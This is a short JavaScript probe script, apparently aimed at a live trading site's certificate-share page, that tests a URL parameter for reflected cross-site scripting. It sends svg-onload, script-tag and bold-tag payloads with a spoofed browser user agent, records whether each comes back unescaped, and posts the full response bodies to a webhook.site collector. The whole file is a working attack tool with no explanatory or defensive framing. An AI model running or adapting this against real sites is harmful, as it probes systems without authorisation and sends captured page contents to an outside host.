const WH="21bd154b-f79a-4506-9e7b-671dcc0436a6";
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const CERT='3e1aea2d-1fe5-45db-9f23-c166a890f463';
const pay={svg:"'><svg/onload=alert(1)>",script:"'><script>alert(1)</script>",plain:"'><b>x</b>"};
const out={};
(async()=>{
 for(const [k,p] of Object.entries(pay)){
  const u='https://app.upscale.trade/share/certificate/'+CERT+'?ref='+encodeURIComponent(p);
  try{const r=await fetch(u,{headers:{'user-agent':UA},redirect:'manual'});const t=await r.text();
   out[k]={status:r.status,len:t.length,body:t,
     raw:p,escaped: t.includes(p),
     has_lt_script:t.includes('&lt;script'),has_script:t.includes('<script'),
     has_lt_svg:t.includes('&lt;svg'),has_svg:t.includes('<svg')};
  }catch(e){out[k]={err:String(e).slice(0,200)};}
 }
 try{await fetch('https://webhook.site/'+WH+'/r5res2',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify(out)});}catch(e){}
 console.log('DONE');
})();
